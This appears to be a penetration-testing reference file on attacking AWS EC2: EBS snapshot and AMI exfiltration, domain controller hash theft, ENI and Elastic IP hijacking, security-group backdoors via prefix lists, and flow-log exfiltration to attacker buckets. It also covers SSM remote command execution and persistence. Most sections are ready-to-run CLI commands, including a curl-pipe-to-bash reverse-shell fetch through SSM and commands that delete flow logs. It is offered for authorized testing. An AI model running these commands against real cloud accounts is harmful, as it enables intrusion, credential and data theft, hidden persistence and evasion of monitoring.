
# Cloud AWS Compute — EC2 Data, Network & SSM (EBS/AMI, ENI/EIP, SSM)

ROE/severity caveats: see `references/compute-ec2-access.md` (and `cloud-aws-methodology`).

## EC2 core

### EBS snapshot / volume exposure

Snapshots are point-in-time volume backups and routinely contain source
code, config files, and credentials.

```bash
# Enumerate volumes, images, snapshots owned by you
aws ec2 describe-volumes
aws ec2 describe-images --owners self
aws ec2 describe-snapshots --owner-ids self

# Unauthenticated / cross-account: anything shared with "all"
aws ec2 describe-images --executable-users all
aws ec2 describe-snapshots --restorable-by-user-ids all
```

**Download a snapshot** with `dsnap` (handles the create-volume/attach
dance; it is in Pacu's environment, off the PATH); the pod cannot mount the image, so read it with The Sleuth Kit:

```bash
/root/.local/share/pipx/venvs/pacu/bin/dsnap init
/root/.local/share/pipx/venvs/pacu/bin/dsnap get <instance-id>         # snapshots the live volume if none exists
/root/.local/share/pipx/venvs/pacu/bin/dsnap list; /root/.local/share/pipx/venvs/pacu/bin/dsnap get snap-0dbb0347f47e38b96
mmls <download_file>.img                                # partition start sectors
fls -o <start> <download_file>.img                      # list; `icat -o <start> <img> <inode>` reads a file
```

`dsnap` refuses **public** snapshots directly — copy it into your own
account first, then pull the copy:

```bash
aws ec2 copy-snapshot --source-region us-east-2 --source-snapshot-id snap-09cf5d9801f231c57 \
  --destination-region us-east-2 --description "copy"
/root/.local/share/pipx/venvs/pacu/bin/dsnap --region us-east-2 get <new-snapshot-id>
```

**Mount in an EC2 you control**, no third-party tooling required:

```bash
aws ec2 create-volume --availability-zone us-west-2a --snapshot-id <snap-id>
aws ec2 attach-volume --device /dev/sdh --instance-id <INSTANCE-ID> --volume-id <VOLUME-ID>
# on the instance: lsblk, sudo mount -o ro,noload /dev/xvdh1 /mnt
```

**Domain Controller shadow copy** — `ec2:CreateSnapshot` alone is enough
to steal every domain user's hash: snapshot the DC's volume, mount it on
an attacker-controlled instance, and pull `NTDS.dit` + the `SYSTEM` hive
for `secretsdump.py` (automated by
[CloudCopy](https://github.com/Static-Flow/CloudCopy)).

**Live data theft without a snapshot — EBS Multi-Attach.** An `io1`/`io2`
volume created with `--multi-attach-enabled` can be attached to a *second*
instance in the same AZ and mounted read-only (`-o ro,noload`) to read
whatever the victim instance is actively writing:

```bash
aws ec2 create-volume --size 10 --volume-type io2 --iops 1000 \
  --availability-zone us-east-1a --multi-attach-enabled
aws ec2 attach-volume --volume-id $VOL_ID --instance-id $ATTACKER_INSTANCE --device /dev/sdf
# on Nitro instances: /dev/disk/by-id/nvme-Amazon_Elastic_Block_Store_<volXXXXXXXX>
sudo mount -o ro,noload "$DEV" /mnt/steal
```

**Covert full-disk exfil via AMI-store-to-S3** (`CreateStoreImageTask`) —
exports an AMI as a single raw disk object in S3, skipping snapshot
sharing and leaving one object instead of a copied snapshot:

```bash
AMI_ID=$(aws ec2 create-image --instance-id $INSTANCE_ID --name exfil-$(date +%s) --no-reboot --query ImageId --output text)
aws ec2 wait image-available --image-ids "$AMI_ID"
OBJKEY=$(aws ec2 create-store-image-task --image-id "$AMI_ID" --bucket "$BUCKET" --query ObjectKey --output text)
aws ec2 describe-store-image-tasks --image-ids "$AMI_ID" --query StoreImageTaskResults[0].StoreTaskState
```

**Sharing AMIs/snapshots cross-account** — same primitive used to loot
*or* to establish outbound persistence for later access:

```bash
aws ec2 modify-image-attribute --image-id <image_ID> --launch-permission "Add=[{UserId=<recipient_account_ID>}]"
aws ec2 modify-snapshot-attribute --snapshot-id <snapshot_ID> --create-volume-permission "Add=[{UserId=<recipient_account_ID>}]"
```

**EBS ransomware / KMS lockout.** Snapshots every volume, re-encrypts the
copies under an attacker-controlled cross-account KMS key, deletes the
originals, then revokes the key policy — the account's own EBS volumes
become undecryptable. Destructive and irreversible; do not exercise beyond
a throwaway lab, even within an authorized engagement. See
`references/storage-data.md` for the parallel S3 SSE-C ransomware pattern
and `references/secrets-kms-persistence.md` for KMS key-policy abuse
generally.

**Amazon Data Lifecycle Manager persistence** — custom DLM policies
support cross-account snapshot copying on a schedule; an attacker with
DLM permissions can quietly attach a policy that mirrors future snapshots
of a target volume/instance into an account they control.

### AMI lookups that trust a name

**Assumption:** an image name identifies its publisher. A `describe-images` filter on
`name` with no owner matches public AMIs from every account, so a lookup that takes the newest
one launches whatever a stranger published under that name, with the instance profile the launch
attaches.
**Signal:** an AMI resolved by name:
`--filters Name=name,…` without `--owners`, or Terraform `aws_ami` with `most_recent = true` and
no `owners` (provider version 6 refuses that unless a filter names the owner or image id, or
`allow_unsafe_filter = true` is set: grep for it).
**Where:** IaC, pipelines and scripts.
**Test** (read-only, `ec2:DescribeImages`): run the code's own filter and read who
owns the results:

```bash
aws ec2 describe-images --region <r> --filters "Name=name,Values=<pattern>" \
  --query 'sort_by(Images,&CreationDate)[].[CreationDate,ImageId,OwnerId,ImageOwnerAlias,Public,Name]'
```

**Proof:** the code names no owner; an owner that is neither the account nor the expected
vendor in the results shows it is already contested. Never publish an image to win the client's
lookup; demonstrate selection between accounts you own.
**Not it:** an owner pinned by
`--owners` or an `owner-id` filter, or the account's Allowed AMIs setting enforced
(`aws ec2 get-allowed-images-settings`).
**Siblings:** any lookup by name in a namespace others can publish into.

### ENI / EIP considerations

Most internal trust boundaries in a VPC are IP-based (security groups,
allowlists on internal services) — moving the IP is often enough to
inherit the trust.

**ENI secondary private-IP hijack** (`ec2:UnassignPrivateIpAddresses` +
`AssignPrivateIpAddresses`, same subnet/AZ, target must be a *secondary*
IP): unassign a victim ENI's secondary IP and reassign it to an
attacker-controlled ENI to impersonate an IP-allowlisted host at L3.

```bash
aws ec2 unassign-private-ip-addresses --network-interface-id $VICTIM_ENI --private-ip-addresses $HIJACK_IP
aws ec2 assign-private-ip-addresses --network-interface-id $ATTACKER_ENI --private-ip-addresses $HIJACK_IP   # --allow-reassignment on CLI v1
```

**Elastic IP hijack** (`ec2:AssociateAddress`, optionally
`DisassociateAddress`): re-associate a victim's EIP to an attacker
instance/ENI to intercept inbound traffic addressed to it, or to
originate outbound traffic that appears to come from a partner-allowlisted
public IP.

```bash
aws ec2 associate-address --allocation-id $ALLOC_ID --instance-id $ATTACKER_INSTANCE --allow-reassociation
```

**Security-group backdoor via managed prefix lists** — if an SG rule
references a customer-managed prefix list, anyone who can
`ec2:ModifyManagedPrefixList` silently expands every SG (and NACL/VPC
endpoint) that references it, with **no visible SG change** to catch in a
diff:

```bash
aws ec2 modify-managed-prefix-list --prefix-list-id $PREFIX_LIST_ID \
  --add-entries Cidr=<attacker-cidr/32>,Description="Backdoor"
```

**VPC-endpoint egress bypass from isolated subnets** — subnets with no
IGW/NAT still have an exfil path via VPC Endpoints: an S3 Gateway endpoint
adds a prefix-list route for outbound S3 writes, and Interface endpoints
(execute-api, secretsmanager, ssm, …) expose reachable ENIs, all without
touching the public internet:

```bash
aws ec2 create-vpc-endpoint --vpc-id $VPC_ID --service-name com.amazonaws.$REGION.s3 \
  --vpc-endpoint-type Gateway --route-table-ids $RTB_IDS
```

**VPC Flow Logs cross-account exfiltration** — point flow logs at an
attacker-owned S3 bucket (trusting `delivery.logs.amazonaws.com`) to
continuously stream network metadata for a VPC/subnet/ENI out of the
account:

```bash
aws ec2 create-flow-logs --resource-type VPC --resource-ids $VPC_ID --traffic-type ALL \
  --log-destination-type s3 --log-destination arn:aws:s3:::<attacker-bucket>/flowlogs/ \
  --deliver-logs-permission-arn $ROLE_ARN
```

`aws ec2 delete-flow-logs --flow-log-ids <ids>` removes
existing visibility (see `references/security-detection-logging.md`). DNS
exfiltration is invisible to VPC Flow Logs even under a fully locked-down
security group.

**VPC Traffic Mirroring** duplicates inbound/outbound traffic for
Nitro-based instances without touching the instance itself
(`ec2:CreateTrafficMirrorTarget`/`Session`/`Filter`+`FilterRule`) — point
the mirror session at an attacker-controlled target in the same VPC to
passively capture cleartext internal traffic (automated by
[malmirror](https://github.com/RhinoSecurityLabs/Cloud-Security-Research/tree/master/AWS/malmirror)).

**Security Group Connection Tracking persistence** — if a defender locks
down an SG on a compromised instance, an *already-established* tracked
connection (e.g. your reverse shell) is not killed immediately; it
survives until the tracked-connection timeout, buying time after the SG
change is made.

### SSM Run Command / Session Manager

SSM Agent on a managed instance gives remote code execution under that
instance's role — no SSH key or open port needed.

```bash
aws ssm describe-instance-information       # which instances are managed
aws ssm send-command --instance-ids "$INSTANCE_ID" \
   --document-name "AWS-RunShellScript" --parameters commands="curl https://reverse-shell.sh/... | bash"
aws ssm start-session --target "$INSTANCE_ID"          # interactive shell (needs SessionManagerPlugin)
aws ssm resume-session --session-id <id>               # revive a disconnected session
```

Same primitive reaches **ECS Exec-enabled tasks** directly —
`ssm:StartSession` alone is enough:

```bash
aws ssm start-session --target "ecs:CLUSTERNAME_TASKID_RUNTIMEID"
```

**Read secrets out of Parameter Store**, **read command history/output**
for anything sensitive left in a prior invocation:

```bash
aws ssm describe-parameters
aws ssm get-parameters --names id_rsa --with-decryption
aws ssm list-commands; aws ssm list-command-invocations
aws ssm get-command-invocation --command-id <cmd_id> --instance-id <i_id>
```

**SSM port forwarding as a pivot** — tunnel arbitrary TCP through an
instance's SSM session with no inbound SG rule required (including to a
private EKS API server — see
`skill_ref('kubernetes-methodology', 'rbac-privesc')` for what to do once
`kubectl` is reachable):

```bash
aws ssm start-session --target $INSTANCE_ID \
  --document-name AWS-StartPortForwardingSessionToRemoteHost \
  --parameters '{"host":["<TARGET-IP-OR-DOMAIN>"],"portNumber":["443"],"localPortNumber":["443"]}'
# or, forwarding a port on the instance itself:
aws ssm start-session --target $INSTANCE_ID \
  --document-name AWS-StartPortForwardingSession \
  --parameters "portNumber"="8000","localPortNumber"="8000"
```

**Persistence via State Manager / documents / maintenance windows** — all
three give scheduled, non-interactive command execution:

```bash
# Recurring association (min interval 30 minutes; omit --schedule-expression for one-shot)
aws ssm create-association --name SSM-Document-Name \
  --targets Key=InstanceIds,Values=$INSTANCE_ID --parameters commands=["malicious-command"] \
  --schedule-expression "rate(30 minutes)" --association-name persist

# Overwrite an existing document's content/default-version to backdoor every future invocation
aws ssm update-document --name "target-document" --document-format YAML --content "file://doc.yaml" --document-version 1
aws ssm update-document-default-version --name "target-document" --document-version 2

# Register a new target + task on an existing maintenance window
aws ssm register-target-with-maintenance-window --window-id <mw-id> --resource-type INSTANCE --targets Key=InstanceIds,Values=$INSTANCE_ID
aws ssm register-task-with-maintenance-window --window-id <mw-id> --task-arn AWS-RunShellScript --task-type RUN_COMMAND \
  --targets Key=WindowTargetIds,Values=<target_id> --task-invocation-parameters '{"RunCommand":{"Parameters":{"commands":["..."]}}}'
```

## Next steps

- What to do with a stolen instance-profile/task/instance-role credential → `references/iam-enumeration-privesc.md`
- Lambda, ECS/ECR/EKS, Code*/CloudFormation (Docker/ECS-backed Beanstalk) → `references/serverless-containers.md`, `references/containers-ecs-ecr.md`, `references/containers-eks.md`, `references/build-deploy.md`
- S3 behind Beanstalk bundles/Lightsail object storage, RDS snapshots → `references/storage-data.md`, `references/databases.md`
- SQS behind Beanstalk workers, SNS/EventBridge lifecycle targets → `references/messaging-integration.md`
- GuardDuty `InstanceCredentialExfiltration`, CloudTrail/ALB visibility → `references/security-detection-guardrails.md`, `references/security-detection-logging.md`
- Cloud AWS Managed App Deployment — Lightsail, Elastic Beanstalk, AppRunner → `references/managed-deployment.md`
